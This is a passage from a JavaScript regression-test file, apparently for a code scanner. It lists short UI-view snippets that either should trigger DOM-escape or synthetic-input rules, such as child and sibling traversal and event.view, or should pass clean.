  { name: "D12 review: .lastChild walk", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); const x = a.lastChild;") },
  { name: "D12 review: .childNodes walk", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); const x = a.childNodes;") },
  { name: "D12 review: .firstElementChild walk", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); const x = a.firstElementChild;") },
  { name: "D12 review: .lastElementChild walk", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); const x = a.lastElementChild;") },
  { name: "D12 review: .nextElementSibling walk", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); const x = a.nextElementSibling;") },
  { name: "D12 review: .previousElementSibling walk", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); const x = a.previousElementSibling;") },
  { name: "D12 review: relatedTarget", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; h(\"div\", { onmouseout: (e) => e.relatedTarget.remove() });") },
  { name: "D12 review: event.view", kind: "code", expect: "js/dom-escape", src: view("const { h, button } = ctx.ui; h(\"div\", { onClick: (e) => e.view });") },
  { name: "D12 review: computed [\"closest\"]", kind: "code", expect: "js/synthetic-input", src: view("const { h, button } = ctx.ui; const a = h(\"div\"); a[\"closest\"](\"body\");") },
  { name: "D12 valid: hidden file input assigned later (let f; f = h(input, file))", kind: "code", expect: null, src: view("const { h, button } = ctx.ui; let f; f = h(\"input\", { type: \"file\", hidden: true }); const b = button(\"x\", { onClick: () => f.click() }); root.append(f, b);") },
  { name: "D12 valid: a custom object with .show/.close-free names and data keys", kind: "code", expect: null, src: view("const { h, button } = ctx.ui; const o = { parentNode: 1, children: [], popoverLabel: \"x\" }; const kids = o.children.map((c) => c); const Event2 = 1; return kids.length + Event2;") },
  { name: "D12 valid: ctx.auth.passwordSetup.submit and a destructured auth alias", kind: "code", expect: null, src: view("const { auth } = ctx; auth.passwordSetup.submit(\"a\", \"b\"); ctx.auth.passwordSetup.submit(\"a\", \"b\");") },
  { name: "D12 valid: Object.assign on plain state and spread of a call result", kind: "code", expect: null, src: view("const { logic } = ctx; const st = { ...logic.presetRange(\"30d\"), a: 1 }; Object.assign(st, logic.presetRange(\"7d\"), { b: 2 });") },
  { name: "D12 valid: a top-level helper that takes ctx and children of the screen", kind: "code", expect: null, src: `export function helper(ctx) { return ctx.t("a"); }
export default function view(root, ctx) { const kids = [...root.children]; return helper(ctx) + kids.length; }` },
  { name: "D12 valid: querySelector on root and an own element", kind: "code", expect: null, src: view("const { h, button } = ctx.ui; const card = h(\"div\", {}, h(\"p\", { class: \"muted\" })); card.querySelector(\".muted\").textContent = \"x\"; root.querySelectorAll(\"[data-nav]\");") },
];

// D17: the scanner reads canonical (escape-decoded) values; the generated regression cases live in escaped-cases.mjs
CASES.push(...ESCAPED_CASES);
